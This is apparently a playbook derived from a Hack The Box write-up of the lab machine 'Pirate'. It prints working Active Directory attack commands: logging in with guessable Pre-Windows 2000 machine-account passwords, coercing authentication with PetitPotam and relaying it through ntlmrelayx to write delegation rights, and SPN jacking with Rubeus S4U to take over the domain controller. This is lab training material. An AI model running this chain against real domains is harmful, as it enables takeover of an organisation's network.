# Pirate

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF275D82B8B3A6D9`
> Repository: momenbasel/htb-writeups
> Original path: machines/hard/Pirate/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/Pirate/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** hard

## Description

Pirate is a multi-host Active Directory attack across two network segments. Initial access exploits Pre-Windows 2000 compatible computer accounts, where the password equals the lowercase machine name truncated to 14 characters. From a Pre2k computer account, the attacker reads a gMSA managed-password and pivots into a second segment via Ligolo-ng. Inside, PetitPotam coerces WEB01 to authenticate, which is relayed to LDAPS to write RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity) granting MS01$ delegation rights over WEB01$. The chain finishes with WriteSPN + S4U2Proxy + altservice, impersonating Administrator on any service - including DC01 - for Domain Admin.

## Concept

Pirate is a multi-host Active Directory attack across two network segments. Initial access exploits Pre-Windows 2000 compatible computer accounts, where the password equals the lowercase machine name truncated to 14 characters. From a Pre2k computer account, the attacker reads a gMSA managed-password and pivots into a second segment via Ligolo-ng. Inside, PetitPotam coerces WEB01 to authenticate, which is relayed to LDAPS to write RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity) granting MS01$ delegation rights over WEB01$. The chain finishes with WriteSPN + S4U2Proxy + altservice, impersonating Administrator on any service - including DC01 - for Domain Admin.

## Objective

Reproduce the documented solution for Pirate and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Pre-Windows 2000 machine accounts with predictable passwords ( truncated 14 chars)
- "Pre-Windows 2000 Compatible Access" group grants null-session-like read on legacy objects
- gMSA (Group Managed Service Account) password read via KDS root key + msDS-ManagedPassword DACL
- Ligolo-ng TCP-IP tunneling for dual-NIC pivot
- PetitPotam (MS-EFSRPC) authentication coercion
- NTLM Relay to LDAPS (ntlmrelayx --delegate-access) to write RBCD
- RBCD (Resource-Based Constrained Delegation) via msDS-AllowedToActOnBehalfOfOtherIdentity
- WriteSPN + altservice + S4U2Proxy for "SPN jacking" lateral

## Tools

nmap, python, crackmapexec, impacket

## Phases

### analysis: 2. Pre-Windows 2000 Accounts

Enumerate legacy machine accounts (account name ending $, userAccountControl = 4128): Pre-Windows 2000 password formula: lowercase machine name (truncated to 14 chars):

```bash
impacket-GetADUsers -all -dc-ip pirate.htb pirate.htb/
nxc smb pirate.htb -u 'guest' -p '' --rid-brute 5000
# discover legacy hosts: LEGACY01$, MS01$
```

### analysis: 2. Pre-Windows 2000 Accounts (command 2)

Enumerate legacy machine accounts (account name ending $, userAccountControl = 4128): Pre-Windows 2000 password formula: lowercase machine name (truncated to 14 chars):

```bash
impacket-getTGT pirate.htb/ms01\$:'ms01' -dc-ip pirate.htb
export KRB5CCNAME=ms01\$.ccache
```

### exploitation: 5. PetitPotam Coerce + NTLM Relay to LDAPS

Relay output: msDS-AllowedToActOnBehalfOfOtherIdentity set to MS01$ on WEB01$.

```bash
# Listen for relayed creds, target LDAPS, write RBCD
impacket-ntlmrelayx -t ldaps://dc01.pirate.htb \
  --delegate-access --escalate-user 'MS01$' --no-smb-server -smb2support

# Coerce WEB01 to auth back to relay listener
python3 PetitPotam.py {target_ip} web01.pirate.htb -u 'gmsa$' -hashes :
```

**Expected:** output: msDS-AllowedToActOnBehalfOfOtherIdentity set to MS01$ on WEB01$.

### analysis: 7. WriteSPN + S4U Altservice (SPN Jacking) to DC

On WEB01, an ACL grants WriteSPN over a DC service account. Add an arbitrary SPN and use S4U2Proxy --altservice to obtain a TGS for any service on DC01: Domain Admin / DA-equivalent access secured.

```bash
Set-DomainObject -Identity 'svc-dc' -Set @{serviceprincipalname='HTTP/dc01.pirate.htb'}
Rubeus.exe s4u /user:svc-dc /rc4: /impersonateuser:Administrator \
           /msdsspn:HTTP/dc01.pirate.htb /altservice:cifs /ptt
dir \\dc01.pirate.htb\C$
```

## Lessons Learned

- Pre-Windows 2000 compatibility is a 25-year-old setting still enabled in modern domains. Its password formula is one of the cheapest initial-access paths in AD.
- gMSA is only as safe as the KDS root key and the PrincipalsAllowedToRetrieveManagedPassword DACL.
- PetitPotam + ntlmrelayx --delegate-access remains the AD-relay one-two punch in 2026.
- RBCD vs. unconstrained delegation: RBCD is harder to detect because it's set as an attribute on the target, not the impersonator.
- WriteSPN + altservice is the modern "Kerberos golden hammer" - any ACL that allows serviceprincipalname write is functionally domain-admin if combined with S4U2Proxy.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/hard/Pirate/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/Pirate/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
